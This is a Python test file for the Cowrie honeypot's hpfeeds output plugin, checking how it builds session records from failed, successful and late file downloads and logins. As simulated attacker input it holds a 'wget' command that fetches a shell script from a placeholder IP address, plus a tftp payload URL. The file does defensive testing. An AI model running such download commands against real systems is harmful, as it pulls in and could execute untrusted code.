# SPDX-FileCopyrightText: 2026 Steve Freegard
#
# SPDX-License-Identifier: BSD-3-Clause

# ABOUTME: The hpfeeds output publishes one record per session; tests cover
# ABOUTME: failed downloads, and events that arrive for a session not open.

from __future__ import annotations

import json
import os
import sys
import tempfile
import types
import unittest
from typing import Any
from unittest.mock import Mock, patch

from twisted.internet.task import Clock

try:
    import hpfeeds.twisted  # noqa: F401
except ImportError:
    # The hpfeeds client is an optional dependency; stub it so the plugin
    # imports.
    _twisted = types.ModuleType("hpfeeds.twisted")
    _twisted.ClientSessionService = Mock  # type: ignore[attr-defined]
    sys.modules["hpfeeds"] = types.ModuleType("hpfeeds")
    sys.modules["hpfeeds.twisted"] = _twisted

from cowrie.output import hpfeeds3

os.environ["COWRIE_HONEYPOT_DATA_PATH"] = "data"
os.environ["COWRIE_HONEYPOT_DOWNLOAD_PATH"] = tempfile.gettempdir()
os.environ["COWRIE_SHELL_FILESYSTEM"] = "src/cowrie/data/fs.pickle"

SESSION = "a1b2c3d4e5f6"
URL = "http://203.0.113.9/bins/x.sh"
SHASUM = "0" * 64


def event(eventid: str, **fields: Any) -> dict[str, Any]:
    return {
        "eventid": eventid,
        "session": SESSION,
        "timestamp": "2026-01-02T03:04:05.000000Z",
        **fields,
    }


CONNECT = event(
    "cowrie.session.connect",
    src_ip="198.51.100.7",
    src_port=40000,
    dst_ip="192.0.2.1",
    dst_port=22,
    protocol="ssh",
)
LOGIN = event("cowrie.login.success", username="root", password="hunter2")
CLOSED = event("cowrie.session.closed", timestamp="2026-01-02T03:05:00.000000Z")


class HpfeedsOutputTests(unittest.TestCase):
    def setUp(self) -> None:
        with patch.object(hpfeeds3.Output, "start", lambda self: None):
            self.out = hpfeeds3.Output()
        self.out.meta = {}
        self.out.closed = {}
        self.out.client = Mock()
        self.clock = Clock()
        patcher = patch.object(hpfeeds3, "reactor", self.clock)
        patcher.start()
        self.addCleanup(patcher.stop)

    def write(self, *events: dict[str, Any]) -> None:
        for ev in events:
            self.out.write(dict(ev))

    def published(self) -> list[dict[str, Any]]:
        records = []
        for call in self.out.client.publish.call_args_list:
            channel, payload = call.args
            self.assertEqual(channel, "cowrie.sessions")
            records.append(json.loads(payload))
        return records

    def test_session_record(self) -> None:
        self.write(
            CONNECT,
            LOGIN,
            event("cowrie.command.input", input="wget " + URL),
            event("cowrie.session.file_download", url=URL, shasum=SHASUM),
            CLOSED,
        )
        (record,) = self.published()
        self.assertEqual(record["session"], SESSION)
        self.assertEqual(record["loggedin"], ["root", "hunter2"])
        self.assertEqual(record["commands"], ["wget " + URL])
        self.assertEqual(record["urls"], [URL])
        self.assertEqual(record["hashes"], [SHASUM])
        self.assertEqual(record["failedUrls"], [])
        self.assertEqual(record["endTime"], CLOSED["timestamp"])
        self.assertNotIn("late", record)

    def test_failed_download_is_in_the_record(self) -> None:
        """A payload host that does not answer the sensor is still an
        indicator: the record had no trace of it."""
        other = "tftp://203.0.113.10:69/y.sh"
        self.write(
            CONNECT,
            event("cowrie.session.file_download.failed", url=URL),
            event("cowrie.session.file_download.failed", url=URL),
            event("cowrie.session.file_download.failed", url=other, error="timeout"),
            event("cowrie.session.file_download.failed"),
            CLOSED,
        )
        (record,) = self.published()
        self.assertEqual(record["failedUrls"], [URL, other])
        self.assertEqual(record["urls"], [])
        self.assertEqual(record["hashes"], [])

    def test_url_that_worked_on_a_retry_did_not_fail(self) -> None:
        self.write(
            CONNECT,
            event("cowrie.session.file_download.failed", url=URL),
            event("cowrie.session.file_download", url=URL, shasum=SHASUM),
            CLOSED,
        )
        (record,) = self.published()
        self.assertEqual(record["urls"], [URL])
        self.assertEqual(record["failedUrls"], [])

    def test_download_after_the_session_closed_gets_its_own_record(self) -> None:
        """A transfer can outlive the client's connection. The event used to
        raise KeyError, and the sample's URL and hash were in no record."""
        self.write(CONNECT, LOGIN, CLOSED)
        self.write(
            event(
                "cowrie.session.file_download",
                url=URL,
                shasum=SHASUM,
                timestamp="2026-01-02T03:05:30.000000Z",
            )
        )
        first, late = self.published()
        self.assertEqual(first["urls"], [])
        self.assertEqual(late["session"], SESSION)
        self.assertIs(late["late"], True)
        self.assertEqual(late["lateTime"], "2026-01-02T03:05:30.000000Z")
        self.assertEqual(late["urls"], [URL])
        self.assertEqual(late["hashes"], [SHASUM])
        self.assertEqual(late["failedUrls"], [])
        self.assertEqual(late["commands"], [])
        for key in ("peerIP", "peerPort", "hostIP", "hostPort", "loggedin"):
            self.assertEqual(late[key], first[key], key)
        self.assertEqual(late["endTime"], CLOSED["timestamp"])

    def test_failed_download_after_the_session_closed(self) -> None:
        self.write(CONNECT, CLOSED)
        self.write(event("cowrie.session.file_download.failed", url=URL))
        _, late = self.published()
        self.assertEqual(late["failedUrls"], [URL])
        self.assertEqual(late["urls"], [])
        self.assertEqual(late["hashes"], [])

    def test_upload_after_the_session_closed(self) -> None:
        self.write(CONNECT, CLOSED)
        self.write(event("cowrie.session.file_upload", shasum=SHASUM))
        _, late = self.published()
        self.assertEqual(late["hashes"], [SHASUM])
        self.assertEqual(late["urls"], [])

    def test_other_events_for_a_closed_session_are_dropped(self) -> None:
        self.write(CONNECT, CLOSED)
        self.write(
            event("cowrie.command.input", input="id"),
            event("cowrie.login.failed", username="a", password="b"),
            event("cowrie.client.version", version="SSH-2.0-x"),
            CLOSED,
        )
        self.assertEqual(len(self.published()), 1)

    def test_event_for_a_session_never_seen_is_dropped(self) -> None:
        """The plugin may be started while sessions are under way."""
        self.write(
            event("cowrie.command.input", input="id"),
            event("cowrie.session.file_download", url=URL, shasum=SHASUM),
            CLOSED,
        )
        self.assertEqual(self.published(), [])

    def test_closed_session_is_forgotten_after_a_while(self) -> None:
        self.write(CONNECT, CLOSED)
        self.assertIn(SESSION, self.out.closed)
        self.clock.advance(self.out.late_seconds + 1)
        self.assertEqual(self.out.closed, {})
        self.write(event("cowrie.session.file_download", url=URL, shasum=SHASUM))
        self.assertEqual(len(self.published()), 1)

    def test_login_without_a_password(self) -> None:
        """A public key login carries no password."""
        self.write(
            CONNECT,
            event("cowrie.login.failed", username="root"),
            event("cowrie.login.success", username="root"),
            CLOSED,
        )
        (record,) = self.published()
        self.assertEqual(record["loggedin"], ["root", None])
        self.assertEqual(record["credentials"], [["root", None]])


if __name__ == "__main__":
    unittest.main()
